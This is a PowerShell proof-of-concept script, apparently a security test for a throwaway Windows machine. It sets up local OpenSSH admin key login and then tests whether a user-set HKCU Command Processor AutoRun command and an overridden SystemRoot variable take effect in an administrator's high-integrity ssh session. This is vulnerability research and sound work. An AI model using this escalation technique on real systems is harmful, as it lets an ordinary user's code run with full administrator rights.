# Whether something the user's own programs can write is run with full rights when an administrator comes in over ssh.
# Only for a machine that is thrown away.
$ErrorActionPreference = 'Continue'; $ProgressPreference = 'SilentlyContinue'
$O = "$env:SystemRoot\System32\OpenSSH"; $T = 'C:\t'; [void](mkdir $T)
if (-not (Get-Service sshd -ErrorAction SilentlyContinue)) { Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0 | Out-Null }
Start-Service sshd
cmd /c "$O\ssh-keygen.exe -q -t ed25519 -N `"`" -C made@up -f $T\k 2>&1"
$a = "$env:ProgramData\ssh\administrators_authorized_keys"; Copy-Item $T\k.pub $a
icacls.exe $a /inheritance:r /grant '*S-1-5-18:F' /grant '*S-1-5-32-544:F' | Out-Null
$opt = "-F NUL -i $T\k -o IdentitiesOnly=yes -o BatchMode=yes -o UserKnownHostsFile=$T\kh -o StrictHostKeyChecking=accept-new"
function Over($line) { cmd /c "$O\ssh.exe $opt -T $env:USERNAME@127.0.0.1 `"$line`" 2>&1" }
'== as it is'; Over 'echo the line ran, root %SystemRoot%'
reg.exe add 'HKCU\Software\Microsoft\Command Processor' /v AutoRun /d "whoami /groups | findstr S-1-16-12288 > $T\autorun.txt" /f | Out-Null
'== with AutoRun'; Over 'echo the line ran'; "AutoRun ran with full rights: $((Test-Path $T\autorun.txt) -and (Get-Item $T\autorun.txt).Length -gt 0)"
reg.exe delete 'HKCU\Software\Microsoft\Command Processor' /v AutoRun /f | Out-Null
reg.exe add 'HKCU\Environment' /v SystemRoot /d "$T\fake" /f | Out-Null; reg.exe add 'HKCU\Environment' /v MADE_UP /d 'seen' /f | Out-Null
'== with SystemRoot in the environment of the user'; Over 'echo root %SystemRoot%, made up %MADE_UP%'
exit 0
